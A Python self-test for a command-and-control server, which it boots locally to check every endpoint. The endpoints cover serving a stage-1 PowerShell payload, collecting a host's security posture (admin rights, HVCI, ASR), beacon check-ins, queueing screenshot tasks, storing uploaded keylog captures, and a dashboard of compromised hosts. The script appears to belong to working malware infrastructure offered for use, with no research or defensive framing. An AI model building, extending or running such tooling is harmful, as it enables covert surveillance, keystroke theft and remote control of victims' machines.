#!/usr/bin/env python3
"""Self-test: boots the C2 in a thread and exercises every endpoint."""
import base64
import json
import sys
import threading
import time
import urllib.request

sys.path.insert(0, ".")
import server as srv  # noqa: E402
from http.server import ThreadingHTTPServer

srv._ensure_dirs()
PORT = 8499
BASE = f"http://127.0.0.1:{PORT}"


def req(path, data=None):
    r = urllib.request.Request(BASE + path, data=data)
    if data is not None:
        r.add_header("Content-Type", "application/json")
    with urllib.request.urlopen(r, timeout=5) as resp:
        return resp.status, resp.read().decode("utf-8", "replace")


def main():
    httpd = ThreadingHTTPServer(("127.0.0.1", PORT), srv.C2)
    t = threading.Thread(target=httpd.serve_forever, daemon=True)
    t.start()
    time.sleep(0.3)

    ok = True

    def check(name, cond, extra=""):
        nonlocal ok
        print(f"  [{'PASS' if cond else 'FAIL'}] {name} {extra}")
        ok = ok and cond

    s, b = req("/health")
    check("GET /health", s == 200 and json.loads(b)["ok"] is True)

    s, b = req("/s1.ps1")
    check("GET /s1.ps1 serves stage-1", s == 200 and "gatekeeper" in b, f"({len(b)} bytes)")

    s, b = req("/posture", json.dumps({"id": "testhost", "lang": "FullLanguage",
                                       "admin": True, "hvci": False, "asr": 0}).encode())
    check("POST /posture", s == 200 and json.loads(b)["ok"] is True)

    s, b = req("/beacon", json.dumps({"id": "testhost", "seq": 1}).encode())
    j = json.loads(b)
    check("POST /beacon (empty queue)", s == 200 and j["tasks"] == [])

    s, b = req("/cmd", json.dumps({"id": "testhost", "task": {"t": "screenshot"}}).encode())
    check("POST /cmd queues task", s == 200)

    s, b = req("/beacon", json.dumps({"id": "testhost", "seq": 2}).encode())
    j = json.loads(b)
    check("POST /beacon drains queue", len(j["tasks"]) == 1 and j["tasks"][0]["t"] == "screenshot")

    s, b = req("/upload", json.dumps({
        "id": "testhost", "type": "keylog",
        "data_b64": base64.b64encode(b"hello from selftest").decode()}).encode())
    check("POST /upload stores capture", s == 200 and json.loads(b)["ok"] is True)

    s, b = req("/dashboard")
    check("GET /dashboard renders hosts+uploads", s == 200 and "testhost" in b and "keylog" in b)

    httpd.shutdown()
    print("\nSELFTEST " + ("PASSED" if ok else "FAILED"))
    sys.exit(0 if ok else 1)


if __name__ == "__main__":
    main()
